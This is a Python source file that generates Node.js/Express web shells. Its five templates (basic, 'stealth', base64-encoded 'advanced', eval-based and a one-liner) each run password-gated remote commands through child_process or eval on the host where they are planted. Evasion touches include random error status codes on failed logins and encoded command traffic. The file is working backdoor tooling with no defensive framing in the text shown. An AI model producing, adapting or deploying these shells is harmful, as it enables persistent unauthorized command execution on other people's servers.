"""
Node.js web shell generator for Express and other frameworks.
"""

import base64
import random

from .base_generator import BaseShellGenerator


class NodeJSShellGenerator(BaseShellGenerator):
    """Generate Node.js web shells."""

    def get_language_name(self) -> str:
        return "Node.js"

    def get_file_extension(self) -> str:
        return ".js"

    def generate_basic_shell(self) -> str:
        """Generate a basic Node.js shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""const express = require('express');
const {{ exec }} = require('child_process');
const crypto = require('crypto');

const app = express();
app.use(express.urlencoded({{ extended: true }}));

app.post('/', (req, res) => {{
    if (!req.body.{pass_var}) {{
        return res.status(404).end();
    }}

    const passHash = crypto.createHash('md5').update(req.body.{pass_var}).digest('hex');
    if (passHash !== '{pass_hash}') {{
        return res.status(404).end();
    }}

    if (req.body.{cmd_var}) {{
        exec(req.body.{cmd_var}, (error, stdout, stderr) => {{
            if (error) {{
                res.send(error.message);
            }} else {{
                res.send(stdout + stderr);
            }}
        }});
    }} else {{
        res.end();
    }}
}});

app.listen(3000, () => {{
    console.log('Server running on port 3000');
}});
"""

    def generate_stealth_shell(self) -> str:
        """Generate a stealth Node.js shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        hash_method = "sha1" if self.obfuscation_level >= 2 else "md5"
        pass_hash = self._get_password_hash(hash_method)

        return f"""const express = require('express');
const {{ exec, execSync }} = require('child_process');
const crypto = require('crypto');

const app = express();
app.use(express.urlencoded({{ extended: true }}));

app.post('/', (req, res) => {{
    if (!req.body.{pass_var}) {{
        return res.status(404).end();
    }}

    const passHash = crypto.createHash('{hash_method}').update(req.body.{pass_var}).digest('hex');
    if (passHash !== '{pass_hash}') {{
        return res.status(Math.floor(Math.random() * 100) + 400).end();
    }}

    if (req.body.{cmd_var}) {{
        try {{
            const output = execSync(req.body.{cmd_var}, {{
                encoding: 'utf8',
                timeout: 30000,
                maxBuffer: 1024 * 1024
            }});
            res.send(output);
        }} catch (error) {{
            try {{
                exec(req.body.{cmd_var}, (err, stdout, stderr) => {{
                    res.send(stdout + stderr);
                }});
            }} catch (e) {{
                res.send(e.message);
            }}
        }}
    }} else {{
        res.end();
    }}
}});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {{
    console.log(`Server running on port ${{PORT}}`);
}});
"""

    def generate_advanced_shell(self) -> str:
        """Generate advanced Node.js shell with encoding."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("sha256")

        return f"""const express = require('express');
const {{ execSync }} = require('child_process');
const crypto = require('crypto');

const app = express();
app.use(express.urlencoded({{ extended: true }}));

app.post('/', (req, res) => {{
    if (!req.body.{pass_var}) {{
        return res.status(404).end();
    }}

    const passHash = crypto.createHash('sha256').update(req.body.{pass_var}).digest('hex');
    if (passHash !== '{pass_hash}') {{
        return res.status(404).end();
    }}

    if (req.body.{cmd_var}) {{
        try {{
            const cmd = Buffer.from(req.body.{cmd_var}, 'base64').toString('utf8');
            const output = execSync(cmd, {{ encoding: 'utf8' }});
            const encoded = Buffer.from(output).toString('base64');
            res.send(encoded);
        }} catch (error) {{
            const encoded = Buffer.from(error.message).toString('base64');
            res.send(encoded);
        }}
    }} else {{
        res.end();
    }}
}});

app.listen(3000);
"""

    def generate_eval_shell(self) -> str:
        """Generate eval-based Node.js shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""const express = require('express');
const crypto = require('crypto');

const app = express();
app.use(express.urlencoded({{ extended: true }}));

app.post('/', (req, res) => {{
    if (!req.body.{pass_var}) {{
        return res.status(404).end();
    }}

    const passHash = crypto.createHash('md5').update(req.body.{pass_var}).digest('hex');
    if (passHash !== '{pass_hash}') {{
        return res.status(404).end();
    }}

    if (req.body.{cmd_var}) {{
        try {{
            const result = eval(req.body.{cmd_var});
            res.send(String(result));
        }} catch (error) {{
            res.send(error.message);
        }}
    }} else {{
        res.end();
    }}
}});

app.listen(3000);
"""

    def generate_oneliner(self) -> str:
        """Generate one-liner Node.js shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""require('express')().use(require('express').urlencoded({{extended:true}})).post('/',(q,s)=>{{const c=require('crypto'),e=require('child_process').execSync;if(q.body.{pass_var}&&c.createHash('md5').update(q.body.{pass_var}).digest('hex')==='{pass_hash}')try{{s.send(e(q.body.{cmd_var},{{encoding:'utf8'}}))}}catch(x){{s.send(x.message)}}else s.status(404).end()}}).listen(3000)"""
